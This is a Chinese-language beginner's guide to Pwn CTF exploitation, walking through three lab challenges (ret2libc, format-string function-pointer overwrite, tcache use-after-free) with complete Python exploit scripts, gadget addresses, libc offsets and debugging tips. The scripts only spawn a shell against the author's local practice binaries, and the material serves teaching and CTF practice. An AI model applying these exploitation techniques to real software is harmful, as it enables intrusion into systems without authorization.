# Pwn 零基础复现手册

> 适用：完全没接触过 Pwn，但会一点 Python、能在 Linux 终端执行命令。
> 目标：从 0 理解并复现终极题集的 3 道 Pwn（ret2libc、格式化字符串、tcache UAF）。
> 所有脚本都在 `/root/桌面/ctf-终极题/pwn/`，已在本机实测通过。

---

## 目录

1. Pwn 到底在做什么
2. 环境与文件准备
3. 必须背下来的基础
4. 通用做题流程
5. P1 ret2libc（栈溢出 + 泄露 libc）
6. P2 格式化字符串（写函数指针）
7. P3 tcache UAF（堆漏洞）
8. GDB 调试速查
9. 踩坑清单（真实踩过的）
10. 学完之后练什么

---

# 1. Pwn 到底在做什么

一句话：**让程序执行本来不会执行的代码，或者读出本来读不到的数据。**

典型路径：

```text
找到输入点 → 输入过长/格式串/释放后使用
   → 覆盖栈上的返回地址 / 改写函数指针 / 改写堆块
   → 控制 rip（程序下一条指令）
   → 调用 win() 或 system("/bin/sh")
   → cat flag.txt
```

三道题的最终目标都一样：

```text
拿到 shell（或直接执行 win）→ cat flag.txt → flag{...}
```

区别只是“怎么控制 rip”：

| 题目 | 漏洞 | 控制方式 |
|---|---|---|
| P1 | 栈缓冲区溢出 | 覆盖返回地址，ROP 调 `system("/bin/sh")` |
| P2 | 格式化字符串 | 改写 `.data` 里的函数指针为 `system` |
| P3 | 释放后使用（UAF） | 改写堆块里的函数指针低 2 字节为 `win` |

---

# 2. 环境与文件准备

## 2.1 题目与脚本位置

```text
/root/桌面/ctf-终极题/pwn/
├── libc_tools.py          # 自动读取符号/ libc 偏移的小工具
├── solve_p1.py            # P1 一键利用
├── solve_p2.py            # P2 一键利用
├── solve_p3.py            # P3 一键利用
├── p1_ret2libc/
│   ├── p1                 # 二进制
│   ├── p1.c               # 源码（学习用）
│   └── flag.txt
├── p2_fmtstr_got/
│   ├── p2
│   ├── p2.c
│   └── flag.txt
└── p3_uaf/
    ├── p3
    ├── p3.c
    └── flag.txt
```

直接跑：

```bash
cd /root/桌面/ctf-终极题/pwn
python3 solve_p1.py
python3 solve_p2.py
python3 solve_p3.py
```

三个脚本都是**纯 Python 标准库**，不需要装 pwntools。

## 2.2 基础工具（本机已有一部分）

```bash
file p1                 # 看是 ELF 还是 PE、多少位、是否 PIE
readelf -h p1           # ELF 头（Type: EXEC/DYN）
readelf -lW p1          # 段表（看 GNU_STACK 是否 RWE）
readelf -s p1 | grep win
objdump -d p1           # 反汇编
nm p1                   # 符号地址
ldd p1                  # 依赖哪个 libc
strings -tx /lib/x86_64-linux-gnu/libc.so.6 | grep '/bin/sh'
```

## 2.3 可选：安装 pwntools / gdb / pwndbg

> 三个脚本不依赖它们；但想系统学 Pwn，建议装。

```bash
# gdb
sudo apt update && sudo apt install -y gdb

# pwntools（Debian 12+ 有 PEP668 限制，用 venv）
python3 -m venv ~/pwnvenv
source ~/pwnvenv/bin/activate
pip install pwntools

# pwndbg（可选，gdb 的增强插件）
git clone https://github.com/pwndbg/pwndbg ~/pwndbg
cd ~/pwndbg && ./setup.sh
```

安装后：

```bash
source ~/pwnvenv/bin/activate
pwn checksec ./p1
```

`checksec` 输出怎么看，见 3.4。

---

# 3. 必须背下来的基础

## 3.1 栈帧长什么样

以 P1 的 `vuln()` 为例：

```c
void vuln(void) {
    char buf[64];
    printf("puts@%p\n", puts);
    printf("input: ");
    read(0, buf, 0x200);
    puts(buf);
}
```

运行时栈（简化）：

```text
高地址
+----------------------+
| 调用者（main）栈帧     |
+----------------------+
| 返回地址 ret          |  <- rbp + 8   ← 溢出要覆盖这里
+----------------------+
| 保存的 rbp            |  <- rbp
+----------------------+
| buf[64]               |  <- rbp - 0x40
| ...                   |
+----------------------+
低地址
```

- `buf` 到 `ret` 的距离 = `64 + 8 = 72` 字节。
- 输入超过 72 字节，就会覆盖返回地址。
- 返回地址写成 `win` 或 ROP 链，程序返回时就跳到我们指定的地方。

> 记住公式：**偏移 = 缓冲区大小 + 保存的 rbp（8 字节，64 位）**。
> 不确定时用 `cyclic`（见第 8 节）实测。

## 3.2 函数调用约定（x86-64 System V）

前 6 个整数/指针参数依次放：

```text
rdi, rsi, rdx, rcx, r8, r9
```

返回值放 `rax`。

调用一个函数时：

```asm
call func     ; 把下一条指令地址压栈（返回地址），然后跳转
ret           ; 从栈顶弹出地址，跳到那里
```

所以想调用 `system("/bin/sh")`，就要：

1. 把 `"/bin/sh"` 的地址放进 `rdi`；
2. 跳到 `system`。

P1 里用 `pop rdi; ret` 这个“gadget”完成第 1 步：

```asm
pop rdi   ; 从栈顶弹一个值到 rdi（我们放 binsh 地址）
ret       ; 再弹一个值作为下一条指令地址（我们放 system）
```

## 3.3 大小端与打包

x86-64 是小端（低字节在低地址）。Python 里：

```python
import struct
struct.pack("<Q", 0x401166)   # b'\x66\x11\x40\x00\x00\x00\x00\x00'
struct.unpack("<Q", b"...")[0]
```

`<Q` = 小端、8 字节无符号。`<H` = 2 字节，`<I` = 4 字节。

## 3.4 保护机制（checksec 五项）

| 保护 | 含义 | 对利用的影响 |
|---|---|---|
| Canary | 栈上放随机数，返回前检查 | 溢出会触发 `__stack_chk_fail`，需要泄露/绕过 |
| NX | 栈/堆不可执行 | 不能直接跳 shellcode，要用 ROP/ret2libc |
| PIE | 代码段地址随机化 | 二进制内地址不固定，需要泄露基址 |
| RELRO | GOT 是否只读 | Full RELRO 时不能改 GOT；Partial 时 `.got.plt` 可写 |
| ASLR | 栈、libc、堆地址随机化 | libc 地址每次不同，需要泄露 |

本套三题：

| 题目 | Canary | NX | PIE | 说明 |
|---|---|---|---|---|
| P1 | 无 | 开 | 无 | 直接 ROP + libc 泄露 |
| P2 | 无 | 开 | 无 | 改 `.data` 函数指针（不是 GOT） |
| P3 | 无 | 开 | 无 | 堆 UAF + 部分覆盖 |

用命令看：

```bash
readelf -h p1 | grep Type          # EXEC = 无 PIE
readelf -s p1 | grep stack_chk     # 没有 __stack_chk_fail = 无 canary
readelf -lW p1 | grep GNU_STACK    # RWE = 栈可执行；RW = NX
readelf -d p1 | grep BIND_NOW      # 有 = Full RELRO；没有 = Partial
```

## 3.5 PLT / GOT / libc

- 程序调用 `puts` 时，实际先跳到 `puts@plt`；
- `puts@plt` 再通过 GOT 表跳到 libc 里的真实 `puts`；
- 所以：
  - `puts@plt` 是**二进制里的固定地址**（无 PIE 时）；
  - GOT 里存的是**libc 里的真实地址**（每次运行随机）。

P1 泄露的就是 GOT 里的真实 `puts` 地址：

```text
libc_base = leaked_puts - puts_offset_in_libc
system    = libc_base + system_offset_in_libc
binsh     = libc_base + binsh_offset_in_libc
```

偏移怎么来：

```bash
objdump -T /lib/x86_64-linux-gnu/libc.so.6 | grep -E ' puts$| system$'
strings -tx /lib/x86_64-linux-gnu/libc.so.6 | grep '/bin/sh'
```

本机（glibc 2.40）：

```text
puts   = 0x7f760
system = 0x528f0
/bin/sh= 0x1a7e43
```

> 换机器/换 libc 后这些偏移会变，**一定要重新查**。`libc_tools.py` 会自动查。

---

# 4. 通用做题流程

```text
1. file / checksec：看架构、保护
2. 跑一遍程序：看它打印什么、读什么、崩溃在哪
3. 找漏洞：溢出点 / 格式串 / 堆操作
4. 算偏移：cyclic 或数栈
5. 找目标：win 符号 / system / gadget / 函数指针
6. 写 exp：本地打通
7. 换远程：改 process 为 remote(ip, port)
```

本地打通的标准：

```text
脚本能稳定打印 flag{pwn_...}
```

---

# 5. P1 ret2libc

## 5.1 题目行为

```c
void vuln(void) {
    char buf[64];
    printf("puts@%p\n", puts);     // 泄露 libc 里 puts 的真实地址
    printf("input: ");
    read(0, buf, 0x200);           // 溢出点：buf 只有 64 字节
    puts(buf);
}
```

保护：无 PIE、无 canary、NX 开。

## 5.2 偏移

`buf[64]` + 保存的 `rbp` 8 字节 = **72**。

```text
'A' * 72  →  覆盖到返回地址
```

## 5.3 泄露 libc 基址

程序第一行输出：

```text
puts@0x7f1f4b384760
```

解析出 `leak`，然后：

```python
base = leak - puts_off
system = base + system_off
binsh = base + sh_off
```

## 5.4 为什么需要多一个 `ret`

`system` 内部可能用到 SSE 对齐指令（`movaps`），要求进入函数时 `rsp` 16 字节对齐。直接用：

```text
pop_rdi; binsh; system
```

有时会在 `system` 里崩溃。多垫一个裸 `ret`：

```text
pop_rdi; binsh; ret; system
```

就能把栈对齐修正。这是 P1 实际踩过的坑。

`ret` 地址 = `pop_rdi + 1`（本二进制里 `0x401167` 就是 `c3`）。

## 5.5 完整 exp（`solve_p1.py`）

```python
import os, re, struct, subprocess, time
from libc_tools import symbol, libc_symbol, binsh_offset

BASE = os.path.dirname(os.path.abspath(__file__))
CWD = os.path.join(BASE, "p1_ret2libc")
P1 = os.path.join(CWD, "p1")

pop_rdi = symbol(P1, "pop_rdi")      # 0x401166
ret = pop_rdi + 1                    # 0x401167
puts_off = libc_symbol("puts")       # 0x7f760
system_off = libc_symbol("system")   # 0x528f0
sh_off = binsh_offset()              # 0x1a7e43

p = subprocess.Popen(["./p1"], cwd=CWD, stdin=subprocess.PIPE,
                     stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
line = p.stdout.readline().decode()
leak = int(re.search(r"0x[0-9a-f]+", line).group(), 16)
base = leak - puts_off

payload = (b"A" * 72
           + struct.pack("<Q", pop_rdi)
           + struct.pack("<Q", base + sh_off)
           + struct.pack("<Q", ret)
           + struct.pack("<Q", base + system_off))

p.stdin.write(payload); p.stdin.flush()
time.sleep(0.3)
p.stdin.write(b"cat flag.txt; echo DONE\n"); p.stdin.flush()
time.sleep(0.3)
p.stdin.write(b"exit\n"); p.stdin.flush()
time.sleep(0.3)
p.stdin.close()
print(p.stdout.read().decode(errors="ignore"))
```

## 5.6 逐行解释

| 代码 | 作用 |
|---|---|
| `p.stdout.readline()` | 读第一行 `puts@0x...` |
| `leak - puts_off` | 得到 libc 基址 |
| `b"A" * 72` | 填满 buf + saved rbp |
| `p64(pop_rdi)` | 覆盖返回地址为 gadget |
| `p64(binsh)` | `pop rdi` 会把它弹进 rdi |
| `p64(ret)` | 栈对齐 |
| `p64(system)` | `ret` 到 system，执行 `system("/bin/sh")` |
| `cat flag.txt` | shell 起来后执行 |

## 5.7 预期输出

```text
[*] pop_rdi=0x401166 puts=0x7f760 system=0x528f0 binsh=0x1a7e43
[*] leak: puts@0x7f...
[*] libc base=0x7f... system=0x7f... binsh=0x7f...
flag{pwn_r3t2l1bc_l34k}
[+] OK
```

## 5.8 常见失败

- **偏移错**：不是 72？用 `cyclic` 实测（第 8 节）。
- **gadget 地址错**：重新编译后地址会变，必须 `nm` 重新取。
- **system 崩溃**：先加一个 `ret` 对齐。
- **libc 偏移错**：`ldd` 看程序用的 libc 是不是你查的那个。
- **收不到 shell**：payload 后不要立刻发命令，等 0.2—0.3 秒。

---

# 6. P2 格式化字符串

## 6.1 题目行为

```c
static void (*fn)(const char *) = puts;   // 位于 .data 的函数指针

void vuln(void) {
    char buf[128];
    printf("puts@%p\n", puts);   // 泄露 libc
    read(0, buf, 127);
    printf(buf);                 // 漏洞：buf 被当成格式串
    read(0, buf, 127);
    printf(buf);
    fn("/bin/sh");               // 目标：把 fn 改成 system
}
```

目标：

```text
fn 从 puts 改成 system  →  fn("/bin/sh") 等价于 system("/bin/sh")
```

> 为什么不用 GOT？因为本程序的 `puts` 是 `GLOB_DAT`，落在只读的 `.got` 段（RELRO 保护），写它会段错误。改 `.data` 里的函数指针更稳。

## 6.2 printf 可变参数

```c
printf("Hello %s %d", name, age);
```

`printf` 不知道你有几个参数，它按格式串去取：

- 前 6 个参数在寄存器（rsi, rdx, rcx, r8, r9，rdi 是格式串本身）；
- 更多参数在栈上。

`printf(buf)` 没有传额外参数，但格式串里的 `%p` 仍然会去寄存器/栈上取“垃圾值”——其中就包括我们放在栈上的 `buf` 内容。

### 常用格式符

| 格式 | 作用 |
|---|---|
| `%p` | 打印一个指针（十六进制） |
| `%s` | 把参数当地址，打印该地址的字符串 |
| `%n` | 把“目前已打印的字符数”写入参数指向的地址（4 字节） |
| `%hn` | 同上，写 2 字节 |
| `%hhn` | 同上，写 1 字节 |
| `%6$p` | 取第 6 个参数（位置参数） |

## 6.3 找 K：buf 是第几个参数

发送：

```text
ABCDEFGH.%1$p.%2$p.%3$p...
```

`ABCDEFGH` 的 8 字节小端值是 `0x4847464544434241`。哪个 `%K$p` 打印出这个值，K 就是 buf 的位置。

本程序输出：

```text
...0x4847464544434241...
```

对应 K = **6**。

## 6.4 写计划

把 `fn`（`0x404030`）的 6 个字节分三次写：

```text
fn+0 : system & 0xffff
fn+2 : (system >> 16) & 0xffff
fn+4 : (system >> 32) & 0xffff
```

每次用：

```text
%<pad>c%<arg>$hn
```

- `%<pad>c`：打印 pad 个字符，让“已打印计数”达到目标值；
- `%<arg>$hn`：把这个计数写到第 arg 个参数指向的地址（2 字节）。

### 计数怎么算

```python
written = 0
for val in vals:
    pad = (val - written) & 0xffff   # 取模，处理“下一个值更小”的情况
    fmt += f"%{pad}c%{arg}$hn"
    written += pad
```

### 地址放哪

把 3 个地址放在格式串偏移 **64** 的位置：

```text
偏移 0..63   : 格式串（%...c%...$hn + 填充）
偏移 64..71  : fn
偏移 72..79  : fn+2
偏移 80..87  : fn+4
```

buf 是第 K 个参数，每个参数 8 字节，所以：

```text
arg(fn)   = K + 64/8 = K + 8
arg(fn+2) = K + 9
arg(fn+4) = K + 10
```

本程序 K=6 → 14、15、16。

> 注意：`A` 填充必须放在所有 `%hn` **之后**，否则会改变打印计数，写错值。

## 6.5 完整 exp（`solve_p2.py`）

```python
import os, re, select, struct, subprocess, time
from libc_tools import symbol, libc_symbol

BASE = os.path.dirname(os.path.abspath(__file__))
CWD = os.path.join(BASE, "p2_fmtstr_got")
P2 = os.path.join(CWD, "p2")

FN = symbol(P2, "fn")                 # 0x404030
puts_off = libc_symbol("puts")
system_off = libc_symbol("system")

def read_avail(fd, timeout=0.5):
    out = b""; end = time.time() + timeout
    while time.time() < end:
        r, _, _ = select.select([fd], [], [], 0.1)
        if not r: continue
        try: b = os.read(fd, 65536)
        except BlockingIOError: continue
        if not b: break
        out += b; end = time.time() + timeout
    return out

# 1. 找 K
p = subprocess.Popen(["./p2"], cwd=CWD, stdin=subprocess.PIPE,
                     stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
fd = p.stdout.fileno()
read_avail(fd, 1.0)
probe = b"ABCDEFGH." + b"".join(b"%%%d$p." % i for i in range(1, 17))
p.stdin.write(probe); p.stdin.flush()
data = read_avail(fd, 1.0).decode(errors="ignore")
p.kill()
K = None
parts = data.split(".")
for j in range(1, len(parts)):
    if parts[j].startswith("0x4847464544434241"):
        K = j; break
assert K, "找不到 K"

# 2. 泄露 libc
p = subprocess.Popen(["./p2"], cwd=CWD, stdin=subprocess.PIPE,
                     stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
fd = p.stdout.fileno()
line = read_avail(fd, 1.0).decode(errors="ignore")
leak = int(re.search(r"0x[0-9a-f]+", line).group(), 16)
base = leak - puts_off
system = base + system_off

# 3. 构造三次 %hn
vals = [system & 0xffff, (system >> 16) & 0xffff, (system >> 32) & 0xffff]
fmt = b""; written = 0
for i, val in enumerate(vals):
    pad = (val - written) & 0xffff
    fmt += b"%" + str(pad).encode() + b"c%" + str(K + 8 + i).encode() + b"$hn"
    written += pad

payload = fmt + b"A" * (64 - len(fmt)) + b"".join(
    struct.pack("<Q", a) for a in [FN, FN + 2, FN + 4])

p.stdin.write(payload); p.stdin.flush()
read_avail(fd, 1.5)                  # 排空大量填充输出
p.stdin.write(b"AAAA\n"); p.stdin.flush()   # 给第二次 read 一点输入
time.sleep(0.3)
p.stdin.write(b"cat flag.txt; echo DONE\n"); p.stdin.flush()
time.sleep(0.4)
p.stdin.write(b"exit\n"); p.stdin.flush()
time.sleep(0.3)
p.stdin.close()
print(read_avail(fd, 2.0).decode(errors="ignore"))
```

## 6.6 关键点解释

- 为什么有两个 `read`？程序设计了两次 `printf(buf)`；第一次用来写 `fn`，第二次随便给点输入，然后程序调用 `fn("/bin/sh")`。
- 为什么输出很大？`%<pad>c` 可能要打印几万个空格；这是正常的。要边跑边排空 stdout，否则管道满了程序会卡住。
- 为什么 `fn` 能变成 `system`？地址 6 字节分三段写，低 2 字节会覆盖原指针的低位，高位补全。
- 如果 K 不是 6？脚本自动探测，`arg` 自动按 K 调整。

## 6.7 预期输出

```text
[*] K=6, fn=0x404030
[*] leak=0x7f... system=0x7f...
...
flag{pwn_fmtstr_g0t_h1j4ck}
[+] OK
```

## 6.8 常见失败

- **段错误**：地址没对齐（偏移不是 64 的倍数）、arg 算错、或误写只读 GOT。
- **输出一半卡住**：没排空 stdout，子进程写满管道阻塞。
- **第二次 read 吃掉命令**：先给一个 `AAAA\n`，等 shell 起来再发 `cat`。
- **计数错**：`pad` 一定要 `& 0xffff`；`A` 填充放在 `%hn` 后面。

---

# 7. P3 tcache UAF

## 7.1 堆与 tcache

程序里：

```c
struct note {
    char data[32];                 // 偏移 0
    void (*print)(const char *);   // 偏移 32
};
notes[8];

struct note *n = malloc(sizeof(struct note));  // 40 字节 -> 0x30 chunk
n->print = myputs;
read(0, n->data, 47);              // 可以越界写到 print
```

- `malloc(40)` 实际分配 0x30 大小的 chunk；
- `free(n)` 后，chunk 进入 **tcache**（同样大小的“空闲块仓库”）；
- 再次 `malloc(40)` 会优先把刚 free 的 chunk 还给你；
- 但 `notes[idx]` 没有置空 → **UAF**：旧指针还能用，且指向已被复用的 chunk。

## 7.2 利用思路

```text
create 0  -> chunk A, print=myputs
create 1  -> chunk B
delete 0  -> chunk A 进 tcache，notes[0] 仍指向 A
create 2  -> 重新拿到 chunk A，notes[2] 和 notes[0] 指向同一块
            data 越界写 -> 覆盖 print 指针
show 2    -> 调用被改写的 print -> win()
```

## 7.3 为什么只改低 2 字节

`myputs` 和 `win` 在同一个二进制、同一页：

```text
myputs = 0x4011b6
win    = 0x4011d1
```

高 6 字节完全相同，只有低 2 字节不同。所以只需把 `print` 的低 2 字节改成 `win & 0xffff`。

```python
payload = b"A" * 32 + struct.pack("<H", win & 0xffff)
```

> 注意：不能加 `\n`。如果 `read` 把换行写进 `print[2]`，指针高位会被改成 `0x0a`，直接崩。脚本里先发 34 字节，再单独发 `\n` 给菜单。

## 7.4 完整 exp（`solve_p3.py`）

```python
import os, struct, subprocess, time
from libc_tools import symbol

BASE = os.path.dirname(os.path.abspath(__file__))
CWD = os.path.join(BASE, "p3_uaf")
P3 = os.path.join(CWD, "p3")

win = symbol(P3, "win")          # 0x4011d1
myputs = symbol(P3, "myputs")    # 0x4011b6
assert (win >> 16) == (myputs >> 16)
low2 = win & 0xffff

p = subprocess.Popen(["./p3"], cwd=CWD, stdin=subprocess.PIPE,
                     stdout=subprocess.PIPE, stderr=subprocess.STDOUT)

def send(b):
    try:
        p.stdin.write(b); p.stdin.flush()
    except BrokenPipeError:
        pass

def seq(items, delay=0.05):
    for b in items:
        send(b); time.sleep(delay)

seq([b"1\n", b"0\n", b"AAAA\n"])      # create 0
seq([b"1\n", b"1\n", b"BBBB\n"])      # create 1
seq([b"2\n", b"0\n"])                 # delete 0
seq([b"1\n", b"2\n"])                 # create 2 -> 复用 chunk
send(b"A" * 32 + struct.pack("<H", low2))   # 改 print 低 2 字节
time.sleep(0.1)
seq([b"\n", b"3\n", b"2\n", b"4\n"])  # show 2 -> win()
time.sleep(0.3)
p.stdin.close()
print(p.stdout.read().decode(errors="ignore"))
```

## 7.5 逐行解释

| 步骤 | 作用 |
|---|---|
| `create 0` | 分配 chunk A |
| `create 1` | 分配 chunk B，避免 A 被合并 |
| `delete 0` | free A，A 进 tcache；notes[0] 未清空 |
| `create 2` | 再次 malloc(40)，拿回 A；notes[2]=A |
| `A*32 + low2` | 覆盖 data 后面的 print 指针低 2 字节 |
| `show 2` | 调用 notes[2]->print(data) → win() |
| `win()` | 打开 flag.txt 并打印 |

## 7.6 预期输出

```text
1) create  2) delete  3) show  4) exit
idx: data: ...
...
idx: flag{pwn_tc4ch3_u4f}
[+] OK
```

## 7.7 常见失败

- **换行写进指针**：`print[2]=0x0a` → 崩溃。用 `read` 而不是 `fgets`，或严格控制字节数。
- **没复用成功**：两次 `malloc` 大小必须一致（都是 40 字节）。
- **show 错对象**：要 show 2（新指针），不是 show 0。
- **win 与 myputs 不同页**：低 2 字节覆盖不够，需要写 6 字节或换利用方式。

---

# 8. GDB 调试速查

安装 gdb 后：

```bash
gdb ./p1
```

常用命令：

```text
set pagination off
b vuln                 # 在 vuln 下断点
run                    # 运行
cyclic 200             # 生成 200 字节有序串
# 把 cyclic 输出作为输入喂给程序，崩溃后：
info registers rip     # 看 rip
x/20gx $rsp            # 看栈
cyclic -l 0x6161616b   # 根据崩溃值算偏移
vmmap                  # 看内存映射（libc 基址）
telescope $rsp 20      # pwndbg：带符号看栈
heap / bins            # pwndbg：看堆/tcache
ni / si                # 单步（不进入/进入函数）
p/x &puts              # 看符号地址
```

无 pwndbg 时：

```text
x/gx 0x404030          # 看 fn 的值
x/8i $rip              # 看当前指令
info proc mappings     # 看 libc 地址
```

调试 P1 的思路：

```text
b *vuln+...（read 之后）
run
输入 72 个 A + 8 个 B
x/20gx $rsp
找到 0x4242424242424242 的位置 → 确认偏移
```

---

# 9. 踩坑清单（真实踩过的）

1. **偏移少 8 字节**：忘记 saved rbp。64 位下通常是 `buf + 8`。
2. **gadget 地址写死**：重新编译后地址变化。每次用 `nm` 重新取。
3. **libc 偏移对不上**：`ldd` 看程序实际加载的 libc；不同系统偏移不同。
4. **system 崩溃**：栈未 16 字节对齐，加一个 `ret`。
5. **payload 里的 `\n`**：`fgets` 会在 `\n` 处截断，地址含 `0x0a` 时利用失败；改用 `read` 或重试。
6. **`read` 把后续命令吃掉**：payload 和 shell 命令之间要 sleep。
7. **`fgets` 预读**：stdio 会缓冲后续输入，execve 后命令丢失；交互时等 shell 起来再发。
8. **写 GOT 段错误**：先看 RELRO；`GLOB_DAT` 在只读 `.got`，`JUMP_SLOT` 才在 `.got.plt`。
9. **格式化字符串计数错**：填充 `A` 必须在 `%hn` 之后；`pad` 要 `& 0xffff`。
10. **stdout 管道满**：`%50000c` 输出几万字节，边跑边读，否则子进程阻塞。
11. **UAF 的换行**：`fgets` 把 `\n` 写到指针高位，指针变成 `0x0a...` 直接崩。
12. **show 了旧下标**：复用后要 show 新下标（notes[2]）。

---

# 10. 学完之后练什么

按顺序：

1. **ret2csu**：没有 `pop rdi` 时，用 `__libc_csu_init` 的 gadget 传参。
2. **canary 泄露**：格式化字符串/溢出泄露 canary，再覆盖返回地址。
3. **ret2dlresolve**：没有 libc 泄露时，伪造动态链接解析。
4. **堆**：double free、tcache poisoning、unsorted bin leak、house of force。
5. **SROP / ORW**：seccomp 环境下的利用。
6. **内核 Pwn**：QEMU + kernel 模块（先不急）。

推荐练习平台：pwn.college、ctf.show、BUUCTF、pwnable.tw。

---

# 附：三题速查

| 题目 | 关键地址/偏移 | 一句话 |
|---|---|---|
| P1 | 偏移 72；`pop_rdi=0x401166`；`ret=0x401167` | 泄露 puts → ret2libc |
| P2 | K=6；`fn=0x404030`；地址放偏移 64 | 3 次 `%hn` 把 fn 改成 system |
| P3 | `myputs=0x4011b6`；`win=0x4011d1` | free 后复用，改 print 低 2 字节 |

> 地址以当前二进制为准；重新编译后请用 `nm` 重新确认，脚本已做自动读取。

---

**复现检查表**

- [ ] 能说清 64 位栈帧里 buf / saved rbp / ret 的位置
- [ ] 能独立用 `nm` 找到 pop_rdi / fn / win
- [ ] 能独立用 `objdump -T` 和 `strings -tx` 找 libc 偏移
- [ ] P1 能解释为什么要多一个 ret
- [ ] P2 能解释 K 怎么找、地址为什么放偏移 64
- [ ] P3 能解释 tcache 复用和为什么只改低 2 字节
- [ ] 三题都能本地稳定打出 flag
